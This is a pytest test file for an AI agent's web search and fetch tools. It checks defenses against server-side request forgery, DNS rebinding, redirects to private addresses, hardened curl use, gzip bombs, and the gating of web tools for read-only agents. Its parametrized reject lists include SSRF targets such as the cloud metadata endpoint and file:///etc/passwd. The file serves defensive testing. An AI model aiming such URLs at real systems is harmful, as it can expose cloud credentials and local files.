import asyncio
import ipaddress
import json
import socket

import httpcore
import httpx
import pytest

from horizon import tools as tools_module
from horizon import webtools
from horizon.runtime import _tool_schemas
from horizon.tools import Toolbox

DDG_HTML = """
<html><body>
<div class="result"><h2 class="result__title"><a rel="nofollow" class="result__a"
 href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fdocs.python.org%2F3%2Flibrary%2Fasyncio.html&amp;rut=abc">asyncio &mdash; Async I/O</a></h2>
<a class="result__snippet" href="//duckduckgo.com/l/?uddg=x">Hello <b>asyncio</b> is a library.</a></div>
<div class="result"><a class="result__a" href="https://example.org/two">Two</a>
<a class="result__snippet">Second snippet</a></div>
<div class="result"><a class="result__a" href="//duckduckgo.com/l/?uddg=http%3A%2F%2F127.0.0.1%2Fadmin">Local</a></div>
<div class="result"><a class="result__a" href="https://duckduckgo.com/y.js?ad=1">Ad</a></div>
</body></html>
"""

PAGE = """<html><head><title> My  Page </title><style>x{}</style></head><body>
<nav>MENU</nav><script>evil()</script><h1>Heading</h1><p>Hello   <b>world</b>.</p>
<ul><li>one</li><li>two</li></ul><noscript>nojs</noscript></body></html>"""


@pytest.fixture
def mock_net(monkeypatch):
    state = {"requests": []}

    def install(handler):
        def client():
            def wrapped(request):
                state["requests"].append(request)
                return handler(request)
            return httpx.AsyncClient(transport=httpx.MockTransport(wrapped), follow_redirects=False,
                                     headers={"User-Agent": "t"})
        monkeypatch.setattr(webtools, "_client", client)

    async def ok(url):
        if not tools_module._is_public_url_shape(url):
            raise ValueError("Local, private, and non-public hosts are not allowed")
    monkeypatch.setattr(tools_module, "_validate_public_url", ok)

    async def no_curl(query):
        return None
    monkeypatch.setattr(webtools, "_curl_ddg", no_curl)
    state["install"] = install
    return state


class _FakeStdin:
    def __init__(self):
        self.data, self.closed = b"", False

    def write(self, data):
        self.data += data

    def close(self):
        self.closed = True


def run(coro):
    return asyncio.run(coro)


def test_parse_search_results_decodes_uddg_and_filters():
    results = webtools.parse_search_results(DDG_HTML, 5)
    assert [r["url"] for r in results] == ["https://docs.python.org/3/library/asyncio.html", "https://example.org/two"]
    assert results[0]["title"] == "asyncio — Async I/O"
    assert results[0]["snippet"] == "Hello asyncio is a library."
    assert len(webtools.parse_search_results(DDG_HTML, 1)) == 1


def test_web_search_posts_query(mock_net, tmp_path):
    mock_net["install"](lambda request: httpx.Response(200, text=DDG_HTML, headers={"content-type": "text/html"}))
    result = run(Toolbox(tmp_path).execute("web_search", {"query": "python asyncio", "max_results": 2}))
    assert result["untrusted_web_content"] is True and len(result["results"]) == 2
    request = mock_net["requests"][0]
    assert request.method == "POST" and b"q=python+asyncio" in request.content


def test_web_search_empty_reports_error_without_playwright(mock_net, tmp_path, monkeypatch):
    mock_net["install"](lambda request: httpx.Response(200, text="<html>captcha</html>"))
    box = Toolbox(tmp_path)

    async def boom(*a, **k):
        raise ImportError("no playwright")
    monkeypatch.setattr(box, "_browser_search", boom)
    result = run(box.execute("web_search", {"query": "x"}))
    assert result["results"] == [] and "no results" in result["error"]


def test_web_search_falls_back_to_browser(mock_net, tmp_path, monkeypatch):
    mock_net["install"](lambda request: httpx.Response(202, text=""))
    box = Toolbox(tmp_path)

    async def fake(query, n):
        return {"query": query, "results": [{"title": "t", "url": "https://a.example/", "snippet": ""}]}
    monkeypatch.setattr(box, "_browser_search", fake)
    assert run(box.execute("web_search", {"query": "x"}))["results"][0]["url"] == "https://a.example/"


def test_web_search_validates_arguments(tmp_path):
    box = Toolbox(tmp_path)
    assert "error" in run(box.execute("web_search", {"query": ""}))
    assert "error" in run(box.execute("web_search", {"query": "a", "max_results": 99}))


def test_web_fetch_html_to_text(mock_net, tmp_path):
    mock_net["install"](lambda request: httpx.Response(200, text=PAGE, headers={"content-type": "text/html; charset=utf-8"}))
    result = run(Toolbox(tmp_path).execute("web_fetch", {"url": "https://example.com/a"}))
    assert result["title"] == "My Page"
    assert result["text"] == "# Heading\n\nHello world.\n\n- one\n- two"
    assert result["truncated"] is False and result["untrusted_web_content"] is True
    assert "evil" not in result["text"] and "MENU" not in result["text"]


def test_web_fetch_paging_and_caps(mock_net, tmp_path):
    mock_net["install"](lambda request: httpx.Response(200, text="a" * 100, headers={"content-type": "text/plain"}))
    box = Toolbox(tmp_path)
    first = run(box.execute("web_fetch", {"url": "https://example.com/", "max_chars": 40}))
    assert len(first["text"]) == 40 and first["truncated"] and first["next_start"] == 40
    last = run(box.execute("web_fetch", {"url": "https://example.com/", "max_chars": 40, "start": 80}))
    assert len(last["text"]) == 20 and not last["truncated"] and "next_start" not in last
    assert "error" in run(box.execute("web_fetch", {"url": "https://example.com/", "max_chars": 10**6}))


def test_web_fetch_download_cap(mock_net, tmp_path, monkeypatch):
    monkeypatch.setattr(webtools, "MAX_DOWNLOAD_BYTES", 1000)
    mock_net["install"](lambda request: httpx.Response(200, text="b" * 5000, headers={"content-type": "text/plain"}))
    result = run(Toolbox(tmp_path).execute("web_fetch", {"url": "https://example.com/", "max_chars": 20000}))
    assert len(result["text"]) == 1000 and result["truncated"] and result["download_capped"]


def test_web_fetch_json_and_binary(mock_net, tmp_path):
    box = Toolbox(tmp_path)
    mock_net["install"](lambda r: httpx.Response(200, json={"a": 1}))
    assert '"a": 1' in run(box.execute("web_fetch", {"url": "https://example.com/x.json"}))["text"]
    mock_net["install"](lambda r: httpx.Response(200, content=b"\x89PNG", headers={"content-type": "image/png"}))
    assert "Unsupported content type" in run(box.execute("web_fetch", {"url": "https://example.com/x.png"}))["error"]
    mock_net["install"](lambda r: httpx.Response(200, content=b"ab\x00cd", headers={"content-type": "text/plain"}))
    assert "Binary" in run(box.execute("web_fetch", {"url": "https://example.com/x"}))["error"]


def test_web_fetch_http_error(mock_net, tmp_path):
    mock_net["install"](lambda r: httpx.Response(404, text="no"))
    assert "HTTP 404" in run(Toolbox(tmp_path).execute("web_fetch", {"url": "https://example.com/"}))["error"]


@pytest.mark.parametrize("url", [
    "http://localhost/", "http://127.0.0.1/", "http://10.0.0.5/", "http://169.254.169.254/latest/meta-data/",
    "https://user:pw@example.com/", "https://example.com:8443/", "ftp://example.com/", "http://[::1]/",
    "http://printer.local/", "file:///etc/passwd"])
def test_web_fetch_rejects_non_public_urls(mock_net, tmp_path, url):
    mock_net["install"](lambda r: pytest.fail("network must not be touched"))
    assert "error" in run(Toolbox(tmp_path).execute("web_fetch", {"url": url}))
    assert not mock_net["requests"]


@pytest.mark.parametrize("location", ["http://169.254.169.254/", "http://localhost:8787/", "https://u:p@example.org/",
                                      "http://192.168.1.1/admin"])
def test_web_fetch_redirect_to_private_rejected(mock_net, tmp_path, location):
    def handler(request):
        if request.url.host == "example.com":
            return httpx.Response(302, headers={"location": location})
        pytest.fail("followed redirect")
    mock_net["install"](handler)
    result = run(Toolbox(tmp_path).execute("web_fetch", {"url": "https://example.com/"}))
    assert "error" in result and len(mock_net["requests"]) == 1


def test_web_fetch_follows_public_redirect_and_loop_limit(mock_net, tmp_path):
    def handler(request):
        if request.url.path == "/old":
            return httpx.Response(301, headers={"location": "/new"})
        return httpx.Response(200, text="done", headers={"content-type": "text/plain"})
    mock_net["install"](handler)
    result = run(Toolbox(tmp_path).execute("web_fetch", {"url": "https://example.com/old"}))
    assert result["url"] == "https://example.com/new" and result["text"] == "done"
    mock_net["install"](lambda r: httpx.Response(302, headers={"location": "/again"}))
    assert "redirects" in run(Toolbox(tmp_path).execute("web_fetch", {"url": "https://example.com/"}))["error"]


def test_schemas_exposed_in_read_only_runs(tmp_path, monkeypatch):
    box = Toolbox(tmp_path)
    read_only = {item["function"]["name"] for item in _tool_schemas(box, writable=False)}
    assert read_only == {"list_files", "read_file"}  # web is opt-in (allow_web) for read-only agents
    opted_in = {item["function"]["name"] for item in _tool_schemas(box, writable=False, allow_web=True)}
    assert opted_in == {"list_files", "read_file"}  # allow_web=true cannot expose the web to a read-only agent
    writable = {item["function"]["name"] for item in _tool_schemas(box, writable=True)}
    assert {"web_search", "web_fetch", "browser_open"} <= writable


def test_web_tools_can_be_disabled(tmp_path, monkeypatch):
    monkeypatch.setenv("HORIZON_WEB_TOOLS", "0")
    box = Toolbox(tmp_path)
    assert not {"web_search", "web_fetch"} & {item["function"]["name"] for item in box.schemas()}
    assert "disabled" in run(box.execute("web_fetch", {"url": "https://example.com/"}))["error"]


def test_web_search_uses_curl_when_python_client_is_challenged(mock_net, tmp_path, monkeypatch):
    mock_net["install"](lambda request: httpx.Response(202, text=""))

    async def curl(query):
        assert query == "python asyncio"
        return DDG_HTML
    monkeypatch.setattr(webtools, "_curl_ddg", curl)
    result = run(Toolbox(tmp_path).execute("web_search", {"query": "python asyncio"}))
    assert result["results"][0]["url"] == "https://docs.python.org/3/library/asyncio.html"


def test_html_to_text_drops_empty_list_and_heading_markers():
    _title, text = webtools.html_to_text("<ul><li><a href='/'></a></li><li>real</li></ul><h3></h3><p>body</p>")
    assert text == "- real\n\nbody"


# ---- DNS pinning ----

def _fake_getaddrinfo(answers):
    """answers: list of IP-lists; each resolution pops the next list (simulates DNS rebinding)."""
    async def getaddrinfo(self, host, port, **kw):
        ips = answers.pop(0) if len(answers) > 1 else answers[0]
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, port)) for ip in ips]
    return getaddrinfo


@pytest.fixture
def pin(monkeypatch):
    connected = []

    async def fake_connect(self, host, port, timeout=None, local_address=None, socket_options=None):
        connected.append((host, port))
        raise httpcore.ConnectError("stop")
    monkeypatch.setattr(httpcore.AnyIOBackend, "connect_tcp", fake_connect)
    return connected


def _resolve_with(monkeypatch, answers):
    monkeypatch.setattr(asyncio.BaseEventLoop, "getaddrinfo", _fake_getaddrinfo(answers))


def test_pinned_backend_connects_to_validated_ip(monkeypatch, pin):
    _resolve_with(monkeypatch, [["93.184.216.34"]])
    with pytest.raises(httpcore.ConnectError):
        run(webtools._PinnedBackend().connect_tcp("example.com", 443))
    assert pin == [("93.184.216.34", 443)]


def test_pinned_backend_blocks_private_and_mixed_answers(monkeypatch, pin):
    _resolve_with(monkeypatch, [["127.0.0.1"]])
    with pytest.raises(ValueError):
        run(webtools._PinnedBackend().connect_tcp("rebind.example", 443))
    _resolve_with(monkeypatch, [["93.184.216.34", "10.0.0.5"]])
    with pytest.raises(ValueError):
        run(webtools._PinnedBackend().connect_tcp("mixed.example", 443))
    with pytest.raises(ValueError):
        run(webtools._PinnedBackend().connect_tcp("127.0.0.1", 11434))
    assert pin == []


def test_rebinding_second_resolution_cannot_reach_loopback(monkeypatch, pin):
    # First lookup (validation) is public, second (connect) is loopback: the connect-time check refuses.
    _resolve_with(monkeypatch, [["93.184.216.34"], ["127.0.0.1"]])
    run(tools_module._validate_public_url("https://rebind.example/"))
    with pytest.raises(ValueError):
        run(webtools._PinnedBackend().connect_tcp("rebind.example", 443))
    assert pin == []


def test_every_redirect_hop_is_pinned(monkeypatch, pin):
    _resolve_with(monkeypatch, [["93.184.216.34"], ["1.1.1.1"]])
    # Skip the pre-check so only the connect-time pin is exercised across hops.
    async def ok(url):
        return None
    monkeypatch.setattr(tools_module, "_validate_public_url", ok)

    async def go():
        async with webtools._client() as client:
            for url in ("https://a.example/", "https://b.example/"):
                with pytest.raises(httpx.ConnectError):
                    await client.get(url)
    run(go())
    assert pin == [("93.184.216.34", 443), ("1.1.1.1", 443)]


def test_client_ignores_proxy_env(monkeypatch):
    monkeypatch.setenv("HTTPS_PROXY", "http://127.0.0.1:3128")
    client = webtools._client()
    assert client._trust_env is False and isinstance(client._transport._pool._network_backend, webtools._PinnedBackend)
    run(client.aclose())


# ---- allow_web ----

def _names(schemas):
    return {s["function"]["name"] for s in schemas}


def test_allow_web_defaults_in_schemas(tmp_path):
    box = Toolbox(tmp_path)
    assert {"web_search", "web_fetch"} <= _names(_tool_schemas(box, writable=True))
    assert not {"web_search", "web_fetch"} & _names(_tool_schemas(box, writable=False))
    assert not {"web_search", "web_fetch"} & _names(_tool_schemas(box, writable=False, allow_web=True))
    assert not {"web_search", "web_fetch"} & _names(_tool_schemas(box, writable=True, allow_web=False))


@pytest.mark.parametrize("value", [0, 0.0, "0", "false", "", "no", 1, "yes"])
def test_allow_web_values_other_than_true_leave_web_off(tmp_path, value):
    assert not {"web_search", "web_fetch"} & _names(_tool_schemas(Toolbox(tmp_path), writable=True, allow_web=value))


def test_allow_web_zero_at_runtime_entry_leaves_web_tools_off(tmp_path):
    from horizon.runtime import Runtime
    from tests.test_runtime import MemoryStore, QueueProvider, assistant

    provider = QueueProvider([assistant("done")])
    runtime = Runtime(MemoryStore(), Toolbox(tmp_path), provider)

    async def go():
        record = runtime.start("c1", "summarize the notes", config={"allow_web": 0})
        await asyncio.gather(runtime.tasks[record["id"]], return_exceptions=True)

    run(go())
    exposed = {item["function"]["name"] for item in provider.requests[0][1] or []}
    assert not exposed & {"web_search", "web_fetch", "browser_search", "browser_open"}
    assert {"list_files", "read_file"} <= exposed  # the writable agent is otherwise unaffected


@pytest.mark.parametrize("value", [0, 0.0, "0", "false", "", "no", 1, "yes", None])
def test_allow_writes_non_true_values_leave_writes_off_and_web_off(tmp_path, value):
    box = Toolbox(tmp_path)
    assert not {"web_search", "web_fetch"} & _names(_tool_schemas(box, writable=True, allow_writes=value))
    assert not {"web_search", "web_fetch"} & _names(_tool_schemas(box, writable=True, allow_web=True,
                                                                  allow_writes=value))


def test_allow_writes_zero_at_runtime_entry_leaves_writes_off(tmp_path):
    from horizon.runtime import Runtime
    from tests.test_runtime import MemoryStore, QueueProvider, assistant

    provider = QueueProvider([assistant("done")])
    runtime = Runtime(MemoryStore(), Toolbox(tmp_path), provider)

    async def go():
        record = runtime.start("c1", "summarize the notes", config={"allow_writes": 0, "allow_web": True})
        await asyncio.gather(runtime.tasks[record["id"]], return_exceptions=True)

    run(go())
    exposed = {item["function"]["name"] for item in provider.requests[0][1] or []}
    assert not exposed & {"web_search", "web_fetch", "browser_search", "browser_open"}  # writes off: no web
    assert {"list_files", "read_file"} <= exposed


@pytest.mark.parametrize("value, writes_exposed", [(0, False), ("false", False), (True, True)])
def test_allow_writes_gate_mutating_tools_in_a_ledger_run(tmp_path, value, writes_exposed):
    from horizon.ledger import MUTATING_TOOLS
    from horizon.runtime import Runtime
    from horizon.store import Store
    from tests.test_runtime import QueueProvider, assistant

    store = Store(tmp_path / "db.sqlite")
    conversation = store.create_conversation()["id"]
    provider = QueueProvider([assistant("done")])
    runtime = Runtime(store, Toolbox(tmp_path), provider)

    async def go():
        record = runtime.start(conversation, "summarize the notes", config={"allow_writes": value})
        await asyncio.gather(runtime.tasks[record["id"]], return_exceptions=True)

    run(go())
    exposed = {item["function"]["name"] for item in provider.requests[0][1] or []}
    assert bool(exposed & MUTATING_TOOLS) is writes_exposed
    # Web follows writes here (allow_web unset): a non-True allow_writes must not keep web on either.
    assert bool(exposed & {"web_search", "web_fetch", "browser_search", "browser_open"}) is writes_exposed


@pytest.mark.parametrize("value, writes_exposed", [(0, False), ("false", False), (False, False), (True, True)])
def test_allow_writes_gate_mutating_tools_without_a_ledger(tmp_path, value, writes_exposed):
    from horizon.ledger import MUTATING_TOOLS
    from horizon.runtime import Runtime
    from tests.test_runtime import MemoryStore, QueueProvider, assistant

    provider = QueueProvider([assistant("done")])
    runtime = Runtime(MemoryStore(), Toolbox(tmp_path), provider)

    async def go():
        record = runtime.start("c1", "summarize the notes", config={"allow_writes": value})
        await asyncio.gather(runtime.tasks[record["id"]], return_exceptions=True)

    run(go())
    exposed = {item["function"]["name"] for item in provider.requests[0][1] or []}
    assert bool(exposed & MUTATING_TOOLS) is writes_exposed  # an in-memory run has no ledger to filter writes
    assert {"list_files", "read_file"} <= exposed


def test_allow_web_kill_switch_still_wins(tmp_path, monkeypatch):
    monkeypatch.setenv("HORIZON_WEB_TOOLS", "0")
    assert not {"web_search", "web_fetch"} & _names(_tool_schemas(Toolbox(tmp_path), writable=True, allow_web=True))


def test_allow_web_profile_validation_and_merge():
    from horizon import ade_api
    assert ade_api.profile_config({"allow_web": False}) == {"allow_web": False}
    with pytest.raises(ValueError):
        ade_api.profile_config({"allow_web": "yes"})
    store = type("S", (), {})()
    ade_api.load_agent = lambda s, n: {"allow_web": False} if n == "p" else {"allow_writes": False}
    try:
        assert ade_api.run_config({"agent": "p", "allow_web": True}, store)["allow_web"] is False
        assert "allow_web" not in ade_api.run_config({"agent": "q"}, store)
        assert ade_api.run_config({"agent": "q", "allow_web": True}, store)["allow_web"] is True
    finally:
        import importlib
        importlib.reload(ade_api)


# ---- review fixes ----

WEB4 = {"web_search", "web_fetch", "browser_search", "browser_open"}


def test_read_only_agent_profile_gets_no_web_tools(tmp_path):
    # Chat runs call _agent_loop(writable=True); allow_writes=false must still withhold web tools.
    box = Toolbox(tmp_path)
    assert not WEB4 & _names(_tool_schemas(box, writable=True, allow_writes=False))
    assert WEB4 <= _names(_tool_schemas(box, writable=True, allow_writes=True))
    assert not WEB4 & _names(_tool_schemas(box, writable=True, allow_web=True, allow_writes=False))


def test_allow_web_false_blocks_browser_tools(tmp_path):
    names = _names(_tool_schemas(Toolbox(tmp_path), writable=True, allow_web=False))
    assert not WEB4 & names and "read_file" in names


def test_member_profile_cannot_override_request_allow_web_false(tmp_path):
    from horizon import runtime
    seen = {}

    class Stub(runtime.Runtime):
        def __init__(self):
            pass

        def _resolve_provider(self, provider_id, model):
            return object()

        def _event(self, *a, **k):
            pass

        async def _agent_loop(self, run_id, conversation_id, provider, messages, agent, writable, max_calls, config, toolbox):
            seen[agent] = config.get("allow_web")
            return "ok"

    class Store:
        def messages(self, _c):
            return []

    rt = Stub()
    rt.store = Store()
    rt.ledger = type("Ledger", (), {"inputs": lambda self, _run_id: {}})()
    rt._chars_per_token = {}
    rt.toolbox = Toolbox(tmp_path)
    provider = type("P", (), {"provider_id": "x"})()
    members = [{"name": "m1", "config": {"allow_web": True, "provider": "x"}},
               {"name": "m2", "config": {"provider": "x"}}]
    config = {"allow_web": False, "agent_profiles": members, "budgets": {"tool_calls": 2, "context_chars": 24_000}}
    run(rt._run_profile_group("r", "c", "hi", provider, config))
    assert seen == {"m1": False, "m2": False}
    config["allow_web"] = True
    run(rt._run_profile_group("r", "c", "hi", provider, config))
    assert seen == {"m1": True, "m2": True}
    config.pop("allow_web")
    run(rt._run_profile_group("r", "c", "hi", provider, config))
    assert seen == {"m1": True, "m2": None}


@pytest.mark.parametrize("ip", ["64:ff9b::7f00:1", "64:ff9b::a00:5", "64:ff9b:1::1", "::ffff:127.0.0.1"])
def test_nat64_targets_rejected(monkeypatch, pin, ip):
    _resolve_with(monkeypatch, [[ip]])
    with pytest.raises(ValueError):
        run(webtools._PinnedBackend().connect_tcp("nat.example", 443))
    with pytest.raises(ValueError):
        run(tools_module._validate_public_url("http://nat.example/"))
    assert not tools_module._is_public_url_shape(f"http://[{ip}]/")
    assert pin == []


class _FakeStream(httpcore.AsyncNetworkStream):
    def __init__(self, payload):
        self.payload = payload

    async def read(self, max_bytes, timeout=None):
        data, self.payload = self.payload, b""
        return data

    async def write(self, buffer, timeout=None):
        pass

    async def aclose(self):
        pass

    def get_extra_info(self, info):
        return None


def test_real_client_redirect_pins_every_hop(monkeypatch):
    """Real _client()/_request(); only getaddrinfo and the TCP connect are stubbed."""
    ips = {"a.example": "93.184.216.34", "b.example": "1.1.1.1"}
    connected = []

    async def getaddrinfo(self, host, port, **kw):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ips[host], port))]

    async def connect(self, host, port, timeout=None, local_address=None, socket_options=None):
        connected.append(host)
        if host == ips["a.example"]:
            return _FakeStream(b"HTTP/1.1 302 Found\r\nLocation: http://b.example/x\r\nContent-Length: 0\r\n\r\n")
        return _FakeStream(b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 4\r\n\r\ndone")

    pinned = []
    original = webtools._PinnedBackend.connect_tcp

    async def spy(self, host, port, *a, **k):
        pinned.append(host)
        return await original(self, host, port, *a, **k)
    monkeypatch.setattr(asyncio.BaseEventLoop, "getaddrinfo", getaddrinfo)
    monkeypatch.setattr(httpcore.AnyIOBackend, "connect_tcp", connect)
    monkeypatch.setattr(webtools._PinnedBackend, "connect_tcp", spy)
    result = run(webtools.web_fetch("http://a.example/"))
    assert result["text"] == "done" and result["url"] == "http://b.example/x"
    assert pinned == ["a.example", "b.example"]  # both hops went through _PinnedBackend
    assert connected == ["93.184.216.34", "1.1.1.1"]  # and connected to the validated IPs


def test_transport_fails_loudly_if_httpcore_internals_change(monkeypatch):
    class Pool:
        pass

    class Transport:
        _pool = Pool()

        def __init__(self, **kw):
            pass
    monkeypatch.setattr(httpx, "AsyncHTTPTransport", Transport)
    with pytest.raises(RuntimeError, match="_network_backend"):
        webtools._pinned_transport()


def test_curl_fallback_is_hardened(monkeypatch):
    import os
    captured = {}

    class Proc:
        returncode = 0
        stdin = _FakeStdin()

        class stdout:
            chunks = [b"<html>x</html>\n200"]

            @classmethod
            async def read(cls, n):
                return cls.chunks.pop(0) if cls.chunks else b""

        async def wait(self):
            return 0

    async def fake_exec(*argv, **kw):
        captured["argv"], captured["kw"] = argv, kw
        captured["proc"] = Proc()
        return captured["proc"]

    async def getaddrinfo(self, host, port, **kw):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]
    monkeypatch.setattr(asyncio.BaseEventLoop, "getaddrinfo", getaddrinfo)
    monkeypatch.setattr(asyncio, "create_subprocess_exec", fake_exec)
    monkeypatch.setattr(webtools, "trusted_executable", lambda name: "/usr/bin/curl")
    assert run(webtools._curl_ddg("secret words")) == "<html>x</html>"
    argv = captured["argv"]
    assert argv[0] == "/usr/bin/curl" and "-q" in argv
    assert argv[argv.index("--noproxy") + 1] == "*"
    assert argv[argv.index("--resolve") + 1] == "html.duckduckgo.com:443:93.184.216.34"
    assert set(captured["kw"]["env"]) <= {"PATH", "LANG"}
    # The query travels on stdin, not in the process arguments.
    assert argv[argv.index("--data-binary") + 1] == "@-" and "secret" not in " ".join(argv)
    assert captured["kw"]["stdin"] == asyncio.subprocess.PIPE
    assert captured["proc"].stdin.data == b"q=secret+words&kl=wt-wt" and captured["proc"].stdin.closed
    # A private resolution is refused without spawning curl.
    captured.clear()

    async def private(self, host, port, **kw):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.0.0.1", port))]
    monkeypatch.setattr(asyncio.BaseEventLoop, "getaddrinfo", private)
    assert run(webtools._curl_ddg("q")) is None and not captured
    assert os.path.isabs(webtools.trusted_executable("curl") or "/")


def test_curl_output_is_capped(monkeypatch):
    killed = []

    class Proc:
        returncode = None
        stdin = _FakeStdin()

        class stdout:
            @staticmethod
            async def read(n):
                return b"x" * n

        def kill(self):
            killed.append(1)
            Proc.returncode = -9

        async def wait(self):
            return 0

    async def fake_exec(*argv, **kw):
        return Proc()

    async def getaddrinfo(self, host, port, **kw):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]
    monkeypatch.setattr(asyncio.BaseEventLoop, "getaddrinfo", getaddrinfo)
    monkeypatch.setattr(asyncio, "create_subprocess_exec", fake_exec)
    monkeypatch.setattr(webtools, "trusted_executable", lambda name: "/usr/bin/curl")
    assert run(webtools._curl_ddg("q")) is None and killed


def test_curl_is_not_killed_after_a_normal_eof(monkeypatch):
    killed = []

    class Proc:
        returncode = None  # still unreaped when stdout reaches EOF, as in real life
        stdin = _FakeStdin()

        class stdout:
            chunks = [b"<html>ok</html>\n200"]

            @classmethod
            async def read(cls, n):
                return cls.chunks.pop(0) if cls.chunks else b""

        def kill(self):
            killed.append(1)

        async def wait(self):
            Proc.returncode = 0
            return 0

    async def fake_exec(*argv, **kw):
        return Proc()

    async def getaddrinfo(self, host, port, **kw):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]
    monkeypatch.setattr(asyncio.BaseEventLoop, "getaddrinfo", getaddrinfo)
    monkeypatch.setattr(asyncio, "create_subprocess_exec", fake_exec)
    monkeypatch.setattr(webtools, "trusted_executable", lambda name: "/usr/bin/curl")
    assert run(webtools._curl_ddg("q")) == "<html>ok</html>" and not killed


def _resolve_to(monkeypatch, *addresses):
    async def getaddrinfo(self, host, port, **kw):
        return [(socket.AF_INET6 if ":" in address else socket.AF_INET, socket.SOCK_STREAM, 6, "", (address, port))
                for address in addresses]
    monkeypatch.setattr(asyncio.BaseEventLoop, "getaddrinfo", getaddrinfo)
    monkeypatch.setattr(webtools, "trusted_executable", lambda name: "/usr/bin/curl")


def test_curl_pins_every_validated_address_in_one_resolve_entry(monkeypatch):
    captured = []

    class Proc:
        returncode = 0
        stdin = _FakeStdin()

        class stdout:
            chunks = [b"<html>x</html>\n200"]

            @classmethod
            async def read(cls, n):
                return cls.chunks.pop(0) if cls.chunks else b""

        async def wait(self):
            return 0

    async def fake_exec(*argv, **kw):
        captured.append(argv)
        return Proc()
    monkeypatch.setattr(asyncio, "create_subprocess_exec", fake_exec)
    _resolve_to(monkeypatch, "93.184.216.34", "2606:2800:220:1::1")
    assert run(webtools._curl_ddg("q")) == "<html>x</html>"
    argv = captured[0]
    assert argv[argv.index("--resolve") + 1] == "html.duckduckgo.com:443:93.184.216.34,[2606:2800:220:1::1]"


def test_curl_is_reaped_when_its_pipe_is_closed_after_an_oversize_read(monkeypatch):
    """The child exits only once its stdout is closed, as when a paused reader never sees EOF."""
    closed = asyncio.Event()

    class Transport:
        def close(self):
            closed.set()

    class Proc:
        returncode = None
        stdin = _FakeStdin()

        class stdout:
            _transport = Transport()

            @staticmethod
            async def read(n):
                return b"x" * n

        def kill(self):
            Proc.returncode = -9

        async def wait(self):
            await closed.wait()  # hangs unless the pipe is closed before the wait
            return Proc.returncode

    async def fake_exec(*argv, **kw):
        return Proc()
    monkeypatch.setattr(asyncio, "create_subprocess_exec", fake_exec)
    _resolve_to(monkeypatch, "93.184.216.34")
    assert run(asyncio.wait_for(webtools._curl_ddg("q"), 5)) is None
    assert closed.is_set()


def test_curl_reap_has_a_deadline_when_the_child_never_exits(monkeypatch):
    class Proc:
        returncode = None
        stdin = _FakeStdin()

        class stdout:
            @staticmethod
            async def read(n):
                return b"x" * n

        def kill(self):
            pass

        async def wait(self):
            await asyncio.Event().wait()

    async def fake_exec(*argv, **kw):
        return Proc()
    monkeypatch.setattr(asyncio, "create_subprocess_exec", fake_exec)
    monkeypatch.setattr(webtools, "CURL_REAP_TIMEOUT", 0.05)
    _resolve_to(monkeypatch, "93.184.216.34")
    assert run(asyncio.wait_for(webtools._curl_ddg("q"), 5)) is None


def test_web_search_curl_fallback_cannot_outlive_the_search_deadline(monkeypatch, tmp_path):
    import time

    class Client:
        async def __aenter__(self):
            return self

        async def __aexit__(self, *_args):
            return None

    async def slow_primary(_client, *_args, **_kwargs):
        await asyncio.sleep(10)

    async def slow_curl(_query):
        await asyncio.sleep(10)
        return DDG_HTML

    monkeypatch.setattr(webtools, "_client", Client)
    monkeypatch.setattr(webtools, "_request", slow_primary)
    monkeypatch.setattr(webtools, "_curl_ddg", slow_curl)
    monkeypatch.setattr(webtools, "SEARCH_PRIMARY_LIMIT", 0.05)
    monkeypatch.setattr(webtools, "TOTAL_DEADLINE", 0.3)
    started = time.monotonic()
    result = run(webtools.web_search("asyncio"))
    assert result["results"] == [] and "error" in result
    assert time.monotonic() - started < 2

    # With the primary budget spent past the whole deadline, curl is not started at all.
    calls = []

    async def record_curl(query):
        calls.append(query)
        return DDG_HTML
    monkeypatch.setattr(webtools, "_curl_ddg", record_curl)
    monkeypatch.setattr(webtools, "SEARCH_PRIMARY_LIMIT", 0.3)
    run(webtools.web_search("asyncio"))
    assert calls == []


def test_explicit_allow_web_on_a_read_only_agent_is_refused_with_a_warning(caplog, monkeypatch):
    import logging
    import horizon.runtime_tools as runtime_module
    from horizon.runtime_tools import _web_allowed
    monkeypatch.setattr(runtime_module, "_READ_ONLY_WEB_WARNED", False)
    assert _web_allowed(False, None) is False
    with caplog.at_level(logging.WARNING):
        assert _web_allowed(False, True) is False
        assert _web_allowed(False, True) is False  # schemas rebuild every turn: the warning is logged once
        assert _web_allowed(True, True, allow_writes=False) is False
    assert "ignored for a read-only agent" in caplog.text
    assert sum("allow_web" in record.getMessage() for record in caplog.records) == 1


def test_trusted_executable_refuses_writable_files_including_the_env_override(tmp_path, monkeypatch):
    from horizon import tools
    binary = tmp_path / "fakecurl"
    binary.write_text("#!/bin/sh\n")
    binary.chmod(0o755)
    monkeypatch.setenv("HORIZON_FAKECURL_PATH", str(binary))
    assert tools.trusted_executable("fakecurl") == str(binary)
    binary.chmod(0o775)
    assert tools.trusted_executable("fakecurl") is None
    monkeypatch.setenv("HORIZON_FAKECURL_PATH", "relative/curl")
    assert tools.trusted_executable("fakecurl") is None
    assert webtools.trusted_executable is tools.trusted_executable


def _stream_response(body: bytes, encoding: str | None, chunk: int = 4096):
    headers = {"content-encoding": encoding} if encoding else {}

    class _Stream(httpx.AsyncByteStream):
        async def __aiter__(self):
            for i in range(0, len(body), chunk):
                yield body[i:i + chunk]

    return httpx.Response(200, headers=headers, stream=_Stream())


def test_client_requests_gzip_deflate():
    assert webtools._client().headers["accept-encoding"] == "gzip, deflate"


def test_gzip_and_deflate_bodies_are_decoded():
    import gzip
    import zlib
    raw = b"hello world " * 1000
    body, capped = run(webtools._read_capped(_stream_response(gzip.compress(raw), "gzip")))
    assert body == raw and not capped
    body, capped = run(webtools._read_capped(_stream_response(zlib.compress(raw), "deflate")))
    assert body == raw and not capped
    co = zlib.compressobj(wbits=-15)
    rawdeflate = co.compress(raw) + co.flush()
    body, capped = run(webtools._read_capped(_stream_response(rawdeflate, "deflate")))
    assert body == raw and not capped


def test_gzip_bomb_is_capped_without_full_decompression(monkeypatch):
    import gzip
    import zlib
